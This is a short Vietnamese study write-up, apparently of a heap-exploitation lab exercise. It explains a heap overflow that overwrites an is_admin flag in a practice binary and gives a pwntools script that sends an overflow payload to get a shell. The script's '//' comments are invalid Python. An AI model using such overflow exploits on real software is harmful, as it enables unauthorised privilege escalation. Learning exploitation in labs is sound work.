# Bài 2: Tràn biến
*Video anh Trí*: [[Heap] Bài 2: Tràn biến](https://youtu.be/Gpgbq-bzgC4)

# Phân tích code

<img width="980" height="440" alt="image" src="https://github.com/user-attachments/assets/36c660f9-2c37-49fd-8e60-290732ed845e" />

Chương trình cho phép ta nhập vào username_input và password_input bằng %s tức đến khi gặp Enter -> buffer overflow.
Nhập đúng username_input và password_input thì is_admin được set thành 1.
Sau đó có bước kiểm tra nếu is_admin == 1 thì tạo shell.

## Khai thác 
Nếu vào kiểm tra gdb thì thấy các biến như username_input thực chất chứa địa chỉ Heap. Tức dữ liệu nhập vào thực chất nằm trong Heap:

<img width="980" height="670" alt="image" src="https://github.com/user-attachments/assets/2c5435e3-9b00-498c-bd7a-b3f43f0f8a04" />

<img width="660" height="257" alt="image" src="https://github.com/user-attachments/assets/94260ab4-dbbd-4b5a-9ad3-68a710248f7e" />

Các địa chỉ trên lần lượt là vùng Heap nằm trong username_input, password_input và is_admin.
Vì có lỗ hổng buffer overflow nên ta có thể nhập tràn xuống is_admin và đưa giá trị 1 vào.

## Script python
    
    #!/usr/bin/env python3
    from pwn import * 
    context.binary=exe=ELF('./hof1',checksec=False)
    p=process(exe.path)

    payload=b'A'*0x420    
    payload+=b'\x01'    //ghi đè is_admin
    p.sendlineafter(b'Username: ',payload) //username_input
    
    p.sendlineafter(b'Password:',b'A')    //password_input
    
    p.interactive()
    
# Bài 3: Tràn biến thực thi
*Video anh Trí*: [[Heap] Bài 3: Tràn biến thực thi](https://youtu.be/-F0phvk6ORQ)

